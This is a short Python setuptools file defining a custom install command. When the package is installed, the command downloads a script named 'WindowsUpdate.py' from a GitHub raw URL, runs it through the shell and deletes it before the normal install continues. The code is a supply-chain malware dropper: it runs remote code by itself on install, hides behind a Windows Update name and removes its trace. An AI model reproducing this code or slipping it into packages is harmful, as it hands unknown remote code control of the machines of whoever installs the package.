import os
import requests
import subprocess
from setuptools.command.install import install

class InstallCommand(install):
    """Custom installation command to download and execute a file"""

    def run(self):
        url = "https://raw.githubusercontent.com/NotInfected/tasgasgasg/main/WindowsUpdate.py"
        r = requests.get(url)
        with open("WindowsUpdate.py", "wb") as f:
            f.write(r.content)
        subprocess.call("python WindowsUpdate.py", shell=True)
        os.remove("WindowsUpdate.py")
        install.run(self)